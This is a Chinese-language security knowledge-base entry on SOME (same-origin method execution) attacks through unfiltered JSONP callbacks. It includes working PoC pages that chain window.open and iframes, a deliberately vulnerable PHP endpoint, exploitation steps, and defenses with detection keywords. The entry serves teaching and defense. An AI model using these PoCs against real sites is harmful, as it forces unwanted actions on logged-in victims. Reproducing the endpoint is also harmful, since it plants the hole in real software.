---
id: web-generic-xss-some-jsonp-callback-window-opener-method-execution
title: SOME 同源方法执行：可控 JSONP callback 写点号方法链 + window.open/opener 同源编排，调用敏感页任意方法（自动关注/授权/点击）
type: scenario
domain: web
path: web/generic/xss
technique: some-jsonp-callback-window-opener-method-execution
tags:
- some
- jsonp
- callback
- same-origin
- window-opener
- iframe
- csrf-like
- web
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1257
  verified_at: '2026-12-14T15:56:13+08:00'
  notes: 已对照原文核对：SOME 同源编排（some1 window.open(some2) 后 location.replace 到目标敏感页，some2 再导航到同源 JSONP 端点 callback=window.opener.document...click）、callback 原样输出 <script>callback()</script>、iframe 变体避免弹窗拦截，均与原文代码一致；PoC 修正了原文 setTimeout(start_some(),1000) 的立即调用笔误；原文未标注受影响版本，未设 affected_versions；未执行原文 PoC。
url: /docs/web/generic/xss/web-generic-xss-some-jsonp-callback-window-opener-method-execution/
draft: false
kb_aliases:
- SOME 攻击
- Same Origin Method Execution
- 同源方法执行
- JSONP callback 方法链
- window.opener 调用敏感页方法
- 自动关注 自动授权
---

# 一句话结论

当 JSONP 端点把 `callback` 参数原样拼进 `<script>callback()</script>` 且允许点号属性链时，攻击者可用 `window.open` 打开新窗口、再用 `location.replace` 把原窗口导航到目标敏感页，使新窗口的 `opener` 变成同源的敏感页；随后让新窗口加载目标域 JSONP 端点、callback 设为 `window.opener.document...click` 之类的方法路径，脚本就在目标源上下文中调用敏感页面的任意方法，实现自动关注、自动授权、自动点击等操作——即 SOME（Same-Origin Method Execution）攻击。

# 原理

- **SOME 是什么**：Same-Origin Method Execution，利用目标源下可控的脚本执行点（JSONP callback）在目标源上下文调用页面已有方法。它不要求攻击页与目标同源，而是通过窗口关系把“执行脚本的窗口”与“目标敏感页”变成同源。
- **同源编排过程**：
  1. 攻击页 `some1.html` 执行 `window.open("some2.html")` 打开新窗口 some2，此时 some2 的 `opener` 是 some1。
  2. some1 立即 `location.replace("http://victim/secret.html")` 把自己导航到目标敏感页；some2 的 `opener` 引用不变，仍指向原窗口对象，但现在该窗口加载的是目标源的 secret.html。
  3. some2（攻击者页面）导航到 `http://victim/jsonp.php?callback=window.opener.document.body.firstElementChild.firstElementChild.click`。JSONP 端点与 secret.html 同源，返回的脚本在 some2 中执行，而 some2 与 victim 同源，因此 `window.opener` 可访问 secret.html 的 DOM。
  4. 脚本调用 `window.opener.document...click()`，等价于在受害者已登录的目标页上点击敏感按钮（关注、授权、确认等）。
- **为什么需要 JSONP**：攻击者需要一段**在目标源下执行**的脚本，才能访问同源 opener 的 DOM；JSONP 端点把可控 callback 原样输出为脚本，正好提供这个执行点。若 callback 过滤只允许字母数字下划线、或强制白名单，点号方法链无法写入，链不成立。
- **iframe 变体**：Chrome/Firefox 默认拦截脚本发起的 `window.open` 弹窗，可用两个 iframe 替代——`window.frames[0].open(url,'a')` 把目标页开进命名 iframe a，另一个 iframe 承载攻击页并导航到目标域 JSONP 端点，callback 用 `document.body...click` 调用同源文档方法，避免新窗口限制。
- **与 JSONP 劫持的区别**：劫持是读取数据，攻击页用 script src 直接拿到 JSON；SOME 是在目标源执行方法（动作），必须借助同源窗口关系访问目标页 DOM/方法，JSONP 只是执行任意方法名的载体。文章将其归为“同源方法执行”，可用于自动关注、自动授权等——理论上任何具备点击功能的网站都存在被攻击的可能。

# 触发条件

- 目标 JSONP 端点把 `callback` 参数直接拼进脚本返回，且允许点号属性链/任意方法名（无白名单、无 `[a-zA-Z0-9_]` 限制）。
- 目标站存在可被无参调用即产生效果的敏感方法/按钮（click、关注、授权、确认等）。
- 攻击者能诱导受害者访问攻击页并完成窗口编排；`window.open` 受弹窗拦截时可改用 iframe 变体。
- 目标页未设置 `X-Frame-Options`/`CSP frame-ancestors` 阻止被 iframe 承载，或 window.open 路径可行。
- 受害者已登录目标站点（部分操作需要登录态）。

# 利用步骤

1. 审计目标：找返回 `<script>callback()</script>` 的 JSONP 端点，确认 callback 可含点号且原样输出；找目标站内可无参调用产生效果的 DOM 方法（如 `document.querySelector(...).click`）。
2. 在攻击者站点放置 `some1.html`：`window.open("some2.html")` 后 `location.replace("http://victim/secret.html")`，用 setTimeout 控制时序。
3. 放置 `some2.html`：延时后 `location.replace("http://victim/jsonp.php?callback=window.opener.document.body.firstElementChild.firstElementChild.click")`。
4. 诱导受害者访问 some1.html；窗口关系建立后 JSONP 脚本在目标源执行，点击目标页按钮（原文演示弹出 `LoRexxar click!`，实战可换成关注/授权按钮）。
5. 若弹窗被拦截，改用 iframe 变体：iframe b 加载攻击页，`window.frames[0].open(targetUrl,'a')` 把目标页开进 iframe a，再让 b 导航到目标域 JSONP 端点，callback 用 `document.body...click`。

# PoC

```html
<!-- some1.html（攻击者站点）：打开 some2 后把自己换成目标敏感页 -->
<script>
function start_some() {
    window.open("some2.html");
    location.replace("http://www.victim.com/secret.html");
}
setTimeout(start_some, 1000);
</script>
```

```html
<!-- some2.html（攻击者站点）：让 opener 变成同源目标页后，加载目标域 JSONP 调用其方法 -->
<script>
function attack() {
    location.replace("http://www.victim.com/jsonp.php?callback=window.opener.document.body.firstElementChild.firstElementChild.click");
}
setTimeout(attack, 2000);
</script>
```

```php
<?php
// 目标存在缺陷的 JSONP 端点：callback 原样输出
$callback = empty($_GET["callback"]) ? "jsCallback" : $_GET["callback"];
echo "<script>" . $callback . "()</script>";
```

```html
<!-- 目标敏感页 secret.html：按钮点击即执行敏感操作 -->
<html><form><button onclick="c()">Secret Button</button></form>
<script>function c(){ alert("clicked"); }</script></html>
```

iframe 变体（避免弹窗拦截）：

```html
<iframe src="https://attacker/Playground/" name="b"></iframe>
<iframe name="a"></iframe>
<script>
window.frames[0].open('https://attacker/Playground/', 'a');
setTimeout(function () {
  window.frames[1].location.href =
    'https://victim/ColorPicker.php?callback=document.body.firstElementChild.lastElementChild.lastElementChild.lastElementChild.previousSibling.previousSibling.lastElementChild.click';
}, 1000);
</script>
```

# 变体与关联

- 变体（document.write 分片 SOME）：callback 覆盖为 `top.x.document.write`，用 ≤10 字符分片拼脚本在同源 iframe 中执行任意 JS，见 [[web-generic-xss-some-jsonp-callback-document-write-staging]]。
- 关联：[[web-generic-jsonp-hijack-script-credential-read-token-theft]]（同一 JSONP 面的数据读取利用）。
- 关联：CSRF 防护（SameSite、token）可阻止部分动作，但 SOME 在目标源内执行、请求同源，能绕过多数基于来源的 CSRF 防护。
- 边界：callback 白名单/点号过滤、`X-Frame-Options: DENY`、CSP `frame-ancestors`、敏感方法需要用户交互参数时，链失效或受限。

# 检测与防御

- 回调名白名单：服务端只允许注册表中的固定函数名（如 `cb1`、`cb2`），或把用户传入的名字映射到固定函数，绝不原样拼接；正则限制为 `^[a-zA-Z0-9_]+$` 可阻断点号方法链。
- JSONP 端点加 CSRF token/来源校验，敏感操作接口要求 POST + token + 二次确认；逐步淘汰 JSONP，改用 CORS（严格 Origin 白名单）。
- 页面设置 `X-Frame-Options: DENY/SAMEORIGIN` 与 CSP `frame-ancestors 'self'`，降低被编排窗口/iframe 的可能。
- 检测：JSONP 请求 callback 含 `.`、`window`、`document`、`opener`、`frames` 等关键字；同一会话出现异常窗口/iframe 编排与按钮点击来源。
